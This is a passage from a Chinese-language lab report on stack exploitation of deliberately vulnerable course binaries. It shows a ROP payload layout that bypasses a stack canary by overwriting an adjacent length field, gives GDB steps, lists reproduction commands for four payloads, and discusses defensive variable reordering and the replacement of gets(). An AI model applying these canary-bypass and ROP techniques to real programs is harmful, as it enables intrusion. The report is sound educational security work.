$$\text{len} = 0\text{xa8} = 168 \quad\Longrightarrow\quad \text{dest} = (rbp - 0\text{xa0}) + 0\text{xa8} = rbp + 8$$

也就是**正好落在返回地址上**。接下来这次 128 字节的 `memcpy` 会从 `rbp+8`
开始往高地址写，**整段跳过位于 `rbp-8` 的 canary**——canary 从头到尾没有被碰过，
函数末尾的校验自然通过。

还有两个细节：

- **源数据**是 `expression[0..127]`，所以返回地址及之后的链内容就写在 payload 的前 128 字节里；
- **输入总长取 280 字节**。`gets()` 会在末尾补一个 `'\0'`，它落在偏移 280
  也就是 canary 的最低字节上；而 glibc 的 canary 最低字节按设计就是 `0x00`，
  所以这唯一的「越界 NUL」不会改变 canary 的值。

### 7.3 payload 结构（`payload_canary.py`）

| 偏移 | 长度 | 内容 | 说明 |
| --- | --- | --- | --- |
| `0x000` | 8 | `0x4018a3` | `pop rdi; ret`（同样是 `41 5f c3` 的错位切法） |
| `0x008` | 8 | `4` | `rdi = 4` |
| `0x010` | 8 | `0x401677` | `grade_eval` |
| `0x018` | 8 | `0x4017f5` | `main` |
| `0x020` | 96 | `0x00` | 补齐到 128 字节（`memcpy` 的长度） |
| `0x080` | 128 | `B` × 128 | `logMsg` 区域，被 `gets()` 覆盖，无实际作用 |
| `0x100` | 4 | `0xa8` | **`f.len = 168`** → `dest = rbp+8` |
| `0x104` | 20 | `C` × 20 | `pad[8]` + 编译器填充 |
| 合计 | **280** | | 末尾的 `'\0'` 落在 canary 最低字节（`0x00`）上 |

执行流程：

```
gets()            写满 expression / logMsg / len（canary 没被碰）
memcpy()          dest = rbp+8 → 把 [pop rdi; 4; grade_eval; main] 写到返回地址处
canary 校验        通过（canary 完好）
leave; ret        → pop rdi → ret → grade_eval(4) → printf(" Hope A ...")
```

### 7.4 验证

```bash
cd attack
python3 ../payload_canary.py | ./dark-log
```

```
Enter a log message:

 Hope A will be your grade!
Enter a log message:
Log saved.
```

**关于结尾的段错误**：`grade_eval` 返回后我们跳回了 `main`，`main` 在入口处
（`mov [rbp-0x8], rax`）会**重新写入自己的 canary**，所以 `main` 的校验仍然通过，
并成功打印 `Log saved.`。随后 `main` 按被我们覆盖成 `0` 的返回地址返回，于是
`rip = 0` 触发 `SIGSEGV`。目标字符串在崩溃前已经输出，评测只看 stdout。

![截图 7-1：GDB 中观察 canary 与 `len` 的位置](images/t7-1.png)

> **截图指南 7-1**：`b *0x4017db`（`memcpy` 内联序列结束处）或 `b *0x401719`，
> 用正常输入（如 8 个字符）跑一次，`x/40gx $rbp-0x120`，截图标出
> `expression` 起点、`logMsg` 起点、`len` 位置和 `canary` 位置（GEF 里 `canary` 命令可直接读 `fs:0x28`）。

![截图 7-2：绕过 canary 后的运行结果](images/t7-2.png)

> **截图指南 7-2**：`cd attack && python3 ../payload_canary.py | ./dark-log`，
> 截图包含 ` Hope A will be your grade!` 与随后打印的 `Log saved.`。

![截图 7-3（对比）：直接溢出到 canary 会触发 stack smashing](images/t7-3.png)

> **截图指南 7-3**：执行 `python3 -c "import sys; sys.stdout.write('A'*300+'\n')" | ./dark-log`，
> 截图应显示 `*** stack smashing detected ***`（或 `__stack_chk_fail` 的 abort 信息），
> 用来和 7-2 的成功结果形成对照。

### 7.5 思考：如何重排局部变量才能让这种利用失效？

**核心问题在于「`len` 与 `expression` 是同一结构体里紧邻的字段」**
——攻击者溢出缓冲区时顺手就能改掉 `len`，而 `len` 又被用作**第二次写的偏移**，
从而获得了「跳过 canary、写到任意位置」的能力。

只要把字段顺序改成「标量在前、缓冲区在后，并让缓冲区紧邻 canary」即可：

```c
struct log_frame {
  int  len;                 /* 放到低地址，永远在缓冲区的「下方」 */
  char logMsg[128];
  char expression[128];     /* 位于最高地址，紧贴 canary */
};
```

理由：

1. **栈上的溢出只会往高地址方向写**。把 `len` 放到 `expression` 之前（更低地址），
   `gets()` 溢出 `expression` 时**永远不可能回头写到 `len`**，`len` 就重新变成了只读的控制数据；
2. 让 `expression` 成为结构体里地址最高的成员，它就**紧挨着编译器插入的 canary**，
   任何越界写都会第一时间命中 canary 并被检测到，攻击者没有机会去改写别的数据；
3. 更进一步，还应**去掉这次多余的 `memcpy`**（它拷贝的正是刚刚读进来的数据，
   没有任何作用），或者至少把长度改成实际长度：

   ```c
   memcpy(f.logMsg, f.expression, strlen(f.expression) + 1);
   ```

   或者干脆用 `fgets(f.expression, sizeof f.expression, stdin)` 读取输入，
   从源头上消除 `gets()` 这个无界写。

这三点合起来正好体现了 Stack Protector 的设计意图：**canary 只有紧贴缓冲区才有效**，
一旦缓冲区与 canary 之间还夹着可被间接利用的数据（如长度、指针、函数指针），
保护就可能被绕开。

---

## 8. 附录

### 8.1 提交物清单

| 文件 | 作用 |
| --- | --- |
| `payload.py` | 任务 3：`dark-calc` 溢出执行 `./malware` |
| `payload_dark.py` | 任务 5：`dark-calc` 栈上 shellcode 调用 `grade_eval(4)` |
| `payload_rop.py` | 任务 6：`dark-calc-nx` ROP 调用 `grade_eval(4)` |
| `payload_canary.py` | 任务 7：`dark-log` 利用 `len` 绕过 canary |
| `实验报告.md` / 导出的 PDF | 本报告 |

### 8.2 复现命令

```bash
cd attack
python3 ../payload.py        | ./dark-calc      # 期望包含 detonated the bomb
python3 ../payload_dark.py   | ./dark-calc      # 期望包含 Hope A will be your grade!
python3 ../payload_rop.py    | ./dark-calc-nx   # 期望包含 Hope A will be your grade!
python3 ../payload_canary.py | ./dark-log       # 期望包含 Hope A will be your grade!
```

### 8.3 四个 payload 的退出状态

| payload | 目标 | 退出状态 | 说明 |
| --- | --- | --- | --- |
| `payload.py` | `dark-calc` | `SIGBUS`(135) | `system()` 之后 `eval` 的 `leave` 用到被覆盖的 `rbp` |
| `payload_dark.py` | `dark-calc` | `0` | 跳板回到 `main` → `exit(0)` |
| `payload_rop.py` | `dark-calc-nx` | `0` | 链尾回到 `main` → `exit(0)` |
| `payload_canary.py` | `dark-log` | `SIGSEGV`(139) | 跳回 `main` 后其返回地址为 0 |

> 四个 payload 的目标字符串都在崩溃（如果有）之前写入 stdout，评测脚本只检查 stdout 内容。
